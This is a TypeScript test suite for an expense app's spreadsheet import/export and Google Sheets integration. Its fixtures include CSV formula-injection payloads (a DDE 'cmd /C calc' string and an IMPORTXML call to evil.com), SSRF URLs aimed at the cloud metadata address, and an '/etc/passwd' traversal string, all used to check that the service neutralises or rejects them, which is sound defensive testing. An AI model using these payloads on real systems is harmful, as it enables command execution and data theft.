import { describe, it } from 'node:test';
import * as assert from 'node:assert/strict';
import * as ExcelJSNs from 'exceljs';

const ExcelJS = ((ExcelJSNs as any).default || ExcelJSNs) as typeof ExcelJSNs;
import axios from 'axios';
import {
  BadRequestException,
  ForbiddenException,
  InternalServerErrorException,
} from '@nestjs/common';
import {
  ExpensesSpreadsheetService,
  MAX_IMPORT_FILE_BYTES,
  MAX_IMPORT_ROWS,
} from '../modules/expenses/expenses-spreadsheet.service';
import { GoogleSheetsExpensesService } from '../modules/expenses/google-sheets-expenses.service';
import { ExpensesService } from '../modules/expenses/expenses.service';
import {
  ExpenseCategory,
  RecordScope,
  TransactionType,
} from '../../../packages/shared/src';

describe('ExpensesSpreadsheetService — Export, Template, Parse & Security', () => {
  const service = new ExpensesSpreadsheetService();

  it('generates .xlsx with Lançamentos and Resumo sheets and round-trips via parseFileToPreview', async () => {
    const buffer = await service.generateExportXlsxBuffer(
      [
        {
          id: 'exp-1',
          description: 'Supermercado Mensal',
          amount: 450.75,
          type: TransactionType.EXPENSE,
          category: ExpenseCategory.FOOD_MARKET,
          date: '2026-12-05T12:00:00.000Z',
          scope: RecordScope.SHARED,
          paidByName: 'Muriel',
        },
        {
          id: 'exp-2',
          description: 'Salário Dezembro',
          amount: 6500,
          type: TransactionType.INCOME,
          category: ExpenseCategory.SALARY,
          date: '2026-12-01T12:00:00.000Z',
          scope: RecordScope.PRIVATE,
          paidByName: 'Muriel',
        },
      ],
      {
        periodLabel: '2026-12',
        totalIncome: 6500,
        totalExpense: 450.75,
        balance: 6049.25,
        totalPrivate: 0,
        totalShared: 450.75,
      },
    );

    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load(buffer as any);
    assert.deepEqual(
      wb.worksheets.map((w) => w.name),
      ['Lançamentos', 'Resumo'],
    );

    const preview = await service.parseFileToPreview({
      buffer,
      fileName: 'nexo-gastos-2026-12.xlsx',
      currentUserId: 'u-1',
      hasHousehold: true,
      householdMembers: [{ id: 'u-1', name: 'Muriel', email: 'muriel@nexo.app' }],
    });

    assert.equal(preview.source, 'excel_import');
    assert.equal(preview.rows.length, 2);
    assert.equal(preview.rows[0].description, 'Supermercado Mensal');
    assert.equal(preview.rows[0].amount, 450.75);
    assert.equal(preview.rows[0].category, ExpenseCategory.FOOD_MARKET);
    assert.equal(preview.rows[0].scope, RecordScope.SHARED);
    assert.equal(preview.rows[1].type, TransactionType.INCOME);
    assert.equal(preview.rows[1].category, ExpenseCategory.SALARY);
  });

  it('generates UTF-8 BOM semicolon CSV and neutralizes Formula Injection payloads', async () => {
    const dangerousItems = [
      {
        id: 'exp-inj-1',
        description: '=SUM(A1:A2)',
        amount: 10,
        type: TransactionType.EXPENSE,
        category: ExpenseCategory.OTHER,
        date: '2026-12-09T12:00:00.000Z',
        scope: RecordScope.PRIVATE,
        paidByName: '+cmd|" /C calc"!A0',
      },
      {
        id: 'exp-inj-2',
        description: '@IMPORTXML("http://evil.com","/")',
        amount: 20,
        type: TransactionType.EXPENSE,
        category: ExpenseCategory.OTHER,
        date: '2026-12-09T12:00:00.000Z',
        scope: RecordScope.PRIVATE,
        paidByName: '-1+1',
      },
    ];

    const csvBuf = service.generateExportCsvBuffer(dangerousItems);
    const csvText = csvBuf.toString('utf8');
    assert.ok(csvText.startsWith('\uFEFFData;Descrição;Valor;Tipo;Categoria;Escopo;Pago por;Parcela'));
    assert.ok(csvText.includes("'=SUM(A1:A2)"));
    assert.ok(csvText.includes("'+cmd|"));
    assert.ok(csvText.includes("'@IMPORTXML"));
    assert.ok(csvText.includes("'-1+1"));

    const xlsxBuf = await service.generateExportXlsxBuffer(dangerousItems, {
      periodLabel: '2026-12',
      totalIncome: 0,
      totalExpense: 30,
      balance: -30,
      totalPrivate: 30,
      totalShared: 0,
    });
    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load(xlsxBuf as any);
    const sheet = wb.getWorksheet('Lançamentos')!;
    assert.equal(sheet.getRow(2).getCell(2).value, "'=SUM(A1:A2)");
    assert.equal(sheet.getRow(2).getCell(7).value, "'+cmd|\" /C calc\"!A0");
  });

  it('generates standard Nexo template .xlsx with Lançamentos and Instruções sheets', async () => {
    const tpl = await service.generateTemplateXlsxBuffer();
    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load(tpl as any);
    assert.deepEqual(
      wb.worksheets.map((w) => w.name),
      ['Lançamentos', 'Instruções'],
    );
    const preview = await service.parseFileToPreview({
      buffer: tpl,
      fileName: 'nexo-modelo-gastos.xlsx',
      currentUserId: 'u-1',
      hasHousehold: true,
    });
    assert.equal(preview.rows.length, 3);
    assert.equal(preview.summary.errorCount, 0);
  });

  it('auto-detects English/Portuguese columns, parses BR currency, Excel serial dates and flags duplicates', () => {
    const dupIndex = new Map<string, string>();
    dupIndex.set(
      service.buildDuplicateSignature('2026-12-09T12:00:00.000Z', 1234.56, 'Supermercado Extra'),
      'existing-exp-99',
    );

    const preview = service.buildPreviewFromMatrix({
      matrix: [
        ['Date', 'Title', 'Amount', 'Category', 'Scope'],
        ['09/12/2026', 'Supermercado Extra', 'R$ 1.234,56', 'Mercado', 'Compartilhado'],
        [46366, 'Uber Aeroporto', '-85,40', 'Transporte', 'Privado'], // 46366 -> 2026-12-10
        ['invalid-date', '', '0', 'Outros', 'Privado'],
      ],
      source: 'csv_import',
      selectedSheet: 'CSV',
      availableSheets: ['CSV'],
      currentUserId: 'u-1',
      hasHousehold: true,
      duplicateIndex: dupIndex,
    });

    assert.equal(preview.summary.totalRows, 3);
    assert.equal(preview.summary.duplicateCount, 1);
    assert.equal(preview.summary.errorCount, 1);
    assert.equal(preview.rows[0].isDuplicate, true);
    assert.equal(preview.rows[0].duplicateOfExpenseId, 'existing-exp-99');
    assert.equal(preview.rows[0].status, 'WARNING');
    assert.equal(preview.rows[1].type, TransactionType.EXPENSE);
    assert.equal(preview.rows[1].amount, 85.4);
    assert.equal(preview.rows[1].category, ExpenseCategory.TRANSPORTATION);
    assert.equal(preview.rows[2].status, 'ERROR');
  });

  it('rejects files over 5MB, invalid MIME/extension, corrupt xlsx magic bytes and >1000 rows', async () => {
    const huge = Buffer.alloc(MAX_IMPORT_FILE_BYTES + 10, 0x41);
    await assert.rejects(
      () =>
        service.parseFileToPreview({
          buffer: huge,
          fileName: 'huge.csv',
          currentUserId: 'u-1',
          hasHousehold: false,
        }),
      BadRequestException,
    );

    await assert.rejects(
      () =>
        service.parseFileToPreview({
          buffer: Buffer.from('hello'),
          fileName: 'malware.exe',
          mimeType: 'application/x-msdownload',
          currentUserId: 'u-1',
          hasHousehold: false,
        }),
      BadRequestException,
    );

    await assert.rejects(
      () =>
        service.parseFileToPreview({
          buffer: Buffer.from('not-a-zip-archive'),
          fileName: 'fake.xlsx',
          currentUserId: 'u-1',
          hasHousehold: false,
        }),
      BadRequestException,
    );

    const tooManyRows: unknown[][] = [['Data', 'Descrição', 'Valor']];
    for (let i = 0; i < MAX_IMPORT_ROWS + 1; i++) {
      tooManyRows.push(['09/12/2026', `Item ${i}`, 10]);
    }
    assert.throws(
      () =>
        service.buildPreviewFromMatrix({
          matrix: tooManyRows,
          source: 'csv_import',
          selectedSheet: 'CSV',
          availableSheets: ['CSV'],
          currentUserId: 'u-1',
          hasHousehold: false,
        }),
      BadRequestException,
    );
  });
});

describe('GoogleSheetsExpensesService — Anti-SSRF & Reauth Handling', () => {
  const spreadsheetSvc = new ExpensesSpreadsheetService();

  it('rejects SSRF URLs and malformed spreadsheet IDs, accepting only official Google Sheets URLs/IDs', () => {
    const gs = new GoogleSheetsExpensesService({} as any, spreadsheetSvc);

    assert.throws(
      () => gs.extractSpreadsheetId('http://169.254.169.254/latest/meta-data/'),
      BadRequestException,
    );
    assert.throws(
      () => gs.extractSpreadsheetId('https://evil.example.com/spreadsheets/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms'),
      BadRequestException,
    );
    assert.throws(
      () => gs.extractSpreadsheetId('http://docs.google.com/spreadsheets/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms'),
      BadRequestException,
    );
    assert.throws(() => gs.extractSpreadsheetId('../../etc/passwd'), BadRequestException);

    const validId = '1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms';
    assert.equal(
      gs.extractSpreadsheetId(`https://docs.google.com/spreadsheets/d/${validId}/edit#gid=0`),
      validId,
    );
    assert.equal(gs.extractSpreadsheetId(validId), validId);
  });

  it('maps Google 403 insufficient scope to GOOGLE_SHEETS_REAUTH_REQUIRED without leaking tokens', async () => {
    const secretToken = 'ya29.super-secret-oauth-token';
    const authSvc: any = {
      getValidGoogleAccessToken: async () => secretToken,
    };
    const gs = new GoogleSheetsExpensesService(authSvc, spreadsheetSvc);

    const origPost = axios.post;
    (axios as any).post = async () => {
      const err: any = new Error('Request failed with status code 403');
      err.response = {
        status: 403,
        data: { error: { status: 'PERMISSION_DENIED', message: `Insufficient scope for ${secretToken}` } },
      };
      throw err;
    };

    try {
      await assert.rejects(
        () =>
          gs.exportToGoogleSheets({
            userId: 'u-1',
            expenses: [],
            meta: {
              periodLabel: '2026-12',
              totalIncome: 0,
              totalExpense: 0,
              balance: 0,
              totalPrivate: 0,
              totalShared: 0,
            },
          }),
        (err: any) => {
          assert.ok(err instanceof ForbiddenException);
          const resp = err.getResponse() as any;
          assert.equal(resp.code, 'GOOGLE_SHEETS_REAUTH_REQUIRED');
          assert.ok(!JSON.stringify(resp).includes(secretToken));
          return true;
        },
      );
    } finally {
      (axios as any).post = origPost;
    }
  });
});

describe('ExpensesService — Privacy Isolation & Transactional Import Commit', () => {
  it('findExportableExpenses NEVER includes partner PRIVATE expenses even when sharePrivateExpenses=true', async () => {
    let capturedWhere: any = null;
    const prisma: any = {
      user: {
        findUnique: async () => ({ householdId: 'hh-1', sharePrivateExpenses: true }),
      },
      expense: {
        findMany: async ({ where }: any) => {
          capturedWhere = where;
          return [
            {
              id: 'my-priv',
              description: 'Meu Privado',
              amount: 50,
              type: TransactionType.EXPENSE,
              category: ExpenseCategory.OTHER,
              date: new Date('2026-12-09T12:00:00.000Z'),
              scope: RecordScope.PRIVATE,
              userId: 'user-a',
              householdId: null,
              user: { id: 'user-a', name: 'Muriel' },
              paidBy: { id: 'user-a', name: 'Muriel' },
            },
          ];
        },
      },
    };

    const svc = new ExpensesService(prisma, { notifyHouseholdPartners: async () => [] } as any, { emit: () => {} } as any);
    const res = await svc.findExportableExpenses('user-a', { month: '2026-12' });

    assert.equal(res.items.length, 1);
    assert.deepEqual(capturedWhere.OR, [
      { userId: 'user-a', scope: RecordScope.PRIVATE },
      { householdId: 'hh-1', scope: RecordScope.SHARED },
    ]);
  });

  it('commitImportedExpenses rejects unknown fields, external paidByUserId, rolls back on error, and sends 1 summary notification for SHARED items', async () => {
    const notificationsSent: any[] = [];
    const persistedRows: any[] = [];
    let shouldFailBatchInsert = false;
    let createManyCalls = 0;
    let capturedTxOptions: any = null;

    const prisma: any = {
      user: {
        findUnique: async () => ({ id: 'user-a', name: 'Muriel', householdId: 'hh-1' }),
        findMany: async () => [{ id: 'user-a' }, { id: 'user-b' }],
      },
      $transaction: async (cb: any, opts?: any) => {
        capturedTxOptions = opts;
        const txStaging: any[] = [];
        const tx = {
          expense: {
            createMany: async ({ data }: any) => {
              createManyCalls++;
              if (shouldFailBatchInsert) {
                throw new Error('Prisma internal timeout 5000 ms details');
              }
              for (const row of data) {
                txStaging.push({
                  id: `exp-${txStaging.length + 1}`,
                  ...row,
                });
              }
              return { count: data.length };
            },
          },
        };
        const result = await cb(tx);
        persistedRows.push(...txStaging);
        return result;
      },
    };

    const svc = new ExpensesService(
      prisma,
      { notifyHouseholdPartners: async (payload: any) => notificationsSent.push(payload) } as any,
      { emit: () => {} } as any,
    );

    // 1. Rejeita campo extra (Zod .strict())
    await assert.rejects(
      () =>
        svc.commitImportedExpenses('user-a', {
          source: 'excel_import',
          extraMaliciousField: true,
          items: [
            {
              description: 'Teste',
              amount: 10,
              type: TransactionType.EXPENSE,
              category: ExpenseCategory.OTHER,
              scope: RecordScope.PRIVATE,
              date: '2026-12-09T12:00:00.000Z',
            },
          ],
        } as any),
      BadRequestException,
    );

    // 2. Rejeita paidByUserId fora do householdId
    await assert.rejects(
      () =>
        svc.commitImportedExpenses('user-a', {
          source: 'excel_import',
          items: [
            {
              description: 'Teste',
              amount: 10,
              type: TransactionType.EXPENSE,
              category: ExpenseCategory.OTHER,
              scope: RecordScope.SHARED,
              date: '2026-12-09T12:00:00.000Z',
              paidByUserId: '00000000-0000-4000-8000-000000000999',
            },
          ],
        }),
      ForbiddenException,
    );

    // 3. Rollback atômico + erro sanitizado (não vaza stack/timeout do Prisma)
    shouldFailBatchInsert = true;
    await assert.rejects(
      () =>
        svc.commitImportedExpenses('user-a', {
          source: 'csv_import',
          items: [
            {
              description: 'Item 1',
              amount: 25,
              type: TransactionType.EXPENSE,
              category: ExpenseCategory.FOOD_MARKET,
              scope: RecordScope.SHARED,
              date: '2026-12-09T12:00:00.000Z',
            },
            {
              description: 'Item 2',
              amount: 50,
              type: TransactionType.EXPENSE,
              category: ExpenseCategory.FOOD_MARKET,
              scope: RecordScope.SHARED,
              date: '2026-12-09T12:00:00.000Z',
            },
          ],
        }),
      (err: any) => {
        assert.ok(err instanceof InternalServerErrorException);
        assert.ok(!err.message.includes('Prisma'));
        return true;
      },
    );
    assert.equal(persistedRows.length, 0);

    // 4. Commit em lote único (createMany) com 65 itens (2 SHARED + 63 PRIVATE) -> 1 chamada createMany + 1 notificação resumida
    shouldFailBatchInsert = false;
    createManyCalls = 0;
    const bulkItems = [
      {
        description: 'Mercado 1',
        amount: 100,
        type: TransactionType.EXPENSE,
        category: ExpenseCategory.FOOD_MARKET,
        scope: RecordScope.SHARED,
        date: '2026-12-09T12:00:00.000Z',
      },
      {
        description: 'Mercado 2',
        amount: 50,
        type: TransactionType.EXPENSE,
        category: ExpenseCategory.FOOD_MARKET,
        scope: RecordScope.SHARED,
        date: '2026-12-09T12:00:00.000Z',
      },
      ...Array.from({ length: 63 }, (_, idx) => ({
        description: `Item Privado ${idx + 1}`,
        amount: 15,
        type: TransactionType.EXPENSE,
        category: ExpenseCategory.RESTAURANT,
        scope: RecordScope.PRIVATE,
        date: '2026-12-09T12:00:00.000Z',
      })),
    ];

    const result = await svc.commitImportedExpenses('user-a', {
      source: 'google_sheets_import',
      items: bulkItems,
    });

    assert.equal(createManyCalls, 1);
    assert.deepEqual(capturedTxOptions, { maxWait: 10000, timeout: 30000 });
    assert.equal(result.createdCount, 65);
    assert.equal(result.sharedCount, 2);
    assert.equal(result.privateCount, 63);
    assert.equal(persistedRows.length, 65);
    assert.equal(persistedRows[0].rawSource, 'google_sheets_import');
    assert.equal(notificationsSent.length, 1);
    assert.ok(notificationsSent[0].body.includes('2 lançamentos compartilhados'));
  });
});
